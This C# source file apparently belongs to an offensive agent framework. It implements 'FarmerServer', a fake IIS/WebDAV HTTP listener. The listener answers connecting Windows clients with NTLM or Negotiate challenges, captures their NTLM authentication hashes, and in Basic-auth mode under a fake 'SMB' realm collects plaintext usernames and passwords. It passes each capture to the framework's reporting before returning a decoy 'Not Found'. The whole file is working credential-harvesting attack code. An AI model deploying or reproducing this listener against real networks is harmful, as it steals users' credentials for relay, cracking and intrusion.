using System.Globalization;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using Agent.Capture;
using Agent.Interfaces;

namespace Agent
{
    public class FarmerServer : CaptureListener
    {
        private const string ServerHeaders = "Server: Microsoft-IIS/6.0\r\nContent-Type: text/html\r\nX-Powered-By: ASP.NET\r\nDAV: 1,2\r\nMS-Author-Via: DAV\r\nAllow: OPTIONS, GET, HEAD, PROPFIND\r\n";
        private static readonly TimeSpan ReadTimeout = TimeSpan.FromSeconds(15);
        private readonly bool _basicAuth;

        public FarmerServer(ILogger logger, IMessageManager manager, string task_id, Action? onStopped = null, X509Certificate2? certificate = null, bool basicAuth = false)
            : base(logger, manager, task_id, onStopped, certificate)
        {
            this._basicAuth = basicAuth;
        }

        // Serves as many requests as the client sends on one connection; each is answered with 401 until a hash arrives.
        protected override async Task HandleClientAsync(Stream stream, string remote, CancellationToken cancellationToken)
        {
            // Latin1 maps 1 byte = 1 char so Content-Length byte counts match StreamReader character reads.
            using var reader = new StreamReader(stream, Encoding.Latin1, false, 1024, leaveOpen: true);
            var exchange = new NtlmExchange();

            while (!_stopping && !cancellationToken.IsCancellationRequested)
            {
                string? line;
                do
                {
                    line = await ReadLineWithTimeoutAsync(reader, cancellationToken);
                }
                while (line is not null && line.Length == 0);

                if (line is null)
                {
                    return;
                }

                var requestLine = line.Split(' ');
                if (requestLine.Length < 3)
                {
                    return;
                }

                var headers = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
                while ((line = await ReadLineWithTimeoutAsync(reader, cancellationToken)) is not null && line.Length > 0)
                {
                    int colonIndex = line.IndexOf(':');
                    if (colonIndex > 0)
                    {
                        headers[line[..colonIndex].Trim()] = line[(colonIndex + 1)..].TrimStart();
                    }
                }

                if (line is null)
                {
                    return;
                }

                bool closeAfterReply = headers.ContainsKey("transfer-encoding") && !headers.ContainsKey("content-length");
                if (!closeAfterReply && !await SkipBodyAsync(reader, headers, cancellationToken))
                {
                    return;
                }

                if (await HandleWebRequestAsync(stream, headers, exchange, remote, closeAfterReply, cancellationToken) || closeAfterReply)
                {
                    return;
                }
            }
        }

        private static async Task<string?> ReadLineWithTimeoutAsync(StreamReader reader, CancellationToken cancellationToken)
        {
            using var readCts = CancellationTokenSource.CreateLinkedTokenSource(cancellationToken);
            readCts.CancelAfter(ReadTimeout);
            return await reader.ReadLineAsync(readCts.Token);
        }

        private static async Task<bool> SkipBodyAsync(StreamReader reader, Dictionary<string, string> headers, CancellationToken cancellationToken)
        {
            if (!headers.TryGetValue("content-length", out string? lengthText)
                || !int.TryParse(lengthText, NumberStyles.None, CultureInfo.InvariantCulture, out int length))
            {
                return true;
            }

            var buffer = new char[4096];
            while (length > 0)
            {
                using var readCts = CancellationTokenSource.CreateLinkedTokenSource(cancellationToken);
                readCts.CancelAfter(ReadTimeout);
                int read = await reader.ReadAsync(buffer.AsMemory(0, Math.Min(buffer.Length, length)), readCts.Token);
                if (read == 0)
                {
                    return false;
                }

                length -= read;
            }

            return true;
        }

        // Returns true once the connection should be closed.
        private async Task<bool> HandleWebRequestAsync(
            Stream stream,
            Dictionary<string, string> headers,
            NtlmExchange exchange,
            string remote,
            bool forceClose,
            CancellationToken cancellationToken)
        {
            if (this._basicAuth)
            {
                return await HandleBasicAuthAsync(stream, headers.GetValueOrDefault("authorization"), remote, forceClose, cancellationToken);
            }

            string? authorization = headers.GetValueOrDefault("authorization");
            if (authorization is null)
            {
                await WriteAsync(stream, "HTTP/1.1 401 Unauthorized\r\n", "NTLM", close: forceClose, cancellationToken);
                return forceClose;
            }

            int spaceIndex = authorization.IndexOf(' ');
            bool isNegotiate = false;
            byte[]? token = null;
            if (spaceIndex > 0)
            {
                string scheme = authorization[..spaceIndex];
                isNegotiate = scheme.Equals("negotiate", StringComparison.OrdinalIgnoreCase);
                try
                {
                    token = Convert.FromBase64String(authorization[(spaceIndex + 1)..].Trim());
                }
                catch (FormatException)
                {
                    token = null;
                }

                // Only the NTLM scheme carries raw NTLMSSP; Negotiate and anything else wraps it in SPNEGO.
                if (!scheme.Equals("ntlm", StringComparison.OrdinalIgnoreCase))
                {
                    token = token is null ? null : Spnego.FindNtlm(token);
                }
            }

            if (token is null)
            {
                await WriteAsync(stream, "HTTP/1.1 401 Unauthorized\r\n", "NTLM", close: forceClose, cancellationToken);
                return forceClose;
            }

            byte[]? challenge = exchange.Handle(token, out NtlmCapture? capture);
            if (capture is not null)
            {
                this.ReportCapture(remote, capture);
                await WriteAsync(stream, "HTTP/1.1 200 OK\r\n", null, close: true, cancellationToken);
                return true;
            }

            // Send NTLM Challenge Response (wrapped in SPNEGO if the client negotiated via Negotiate)
            string authenticate;
            if (challenge is null)
            {
                authenticate = isNegotiate ? "Negotiate" : "NTLM";
            }
            else if (isNegotiate)
            {
                authenticate = "Negotiate " + Convert.ToBase64String(Spnego.NegTokenResp(1, challenge, false));
            }
            else
            {
                authenticate = "NTLM " + Convert.ToBase64String(challenge);
            }

            await WriteAsync(stream, "HTTP/1.1 401 Unauthorized\r\n", authenticate, close: forceClose, cancellationToken);
            return forceClose;
        }

        private async Task<bool> HandleBasicAuthAsync(
            Stream stream,
            string? authorization,
            string remote,
            bool forceClose,
            CancellationToken cancellationToken)
        {
            if (string.IsNullOrEmpty(authorization))
            {
                await WriteAsync(stream, "HTTP/1.1 401 Unauthorized\r\n", "Basic realm=\"SMB\"", close: forceClose, cancellationToken);
                return forceClose;
            }

            if (!authorization.StartsWith("basic ", StringComparison.OrdinalIgnoreCase) || string.IsNullOrWhiteSpace(authorization[6..]))
            {
                await WriteAsync(stream, "HTTP/1.1 401 Unauthorized\r\n", "Basic realm=\"SMB\"", close: true, cancellationToken);
                return true;
            }

            string credentials;
            try
            {
                credentials = Encoding.UTF8.GetString(Convert.FromBase64String(authorization[6..].Trim()));
            }
            catch (FormatException)
            {
                await WriteAsync(stream, "HTTP/1.1 401 Unauthorized\r\n", "Basic realm=\"SMB\"", close: true, cancellationToken);
                return true;
            }

            int colonIndex = credentials.IndexOf(':');
            this.ReportCapture(
                remote,
                null,
                colonIndex < 0 ? credentials : credentials[..colonIndex],
                colonIndex < 0 ? string.Empty : credentials[(colonIndex + 1)..]);
            await WriteAsync(stream, "HTTP/1.1 200 OK\r\n", null, close: true, cancellationToken);
            return true;
        }

        private static async Task WriteAsync(Stream stream, string status, string? authenticate, bool close, CancellationToken cancellationToken)
        {
            var response = new StringBuilder(status);
            response.Append(ServerHeaders);
            if (authenticate is not null)
            {
                response.Append("WWW-Authenticate: ").Append(authenticate).Append("\r\n");
            }

            response.Append(close
                ? "Connection: Close\r\nContent-Length: 11\r\n\r\nNot Found\r\n"
                : "Connection: Keep-Alive\r\nContent-Length: 0\r\n\r\n");
            byte[] bytes = Encoding.ASCII.GetBytes(response.ToString());
            await stream.WriteAsync(bytes, cancellationToken);
            await stream.FlushAsync(cancellationToken);
        }
    }
}
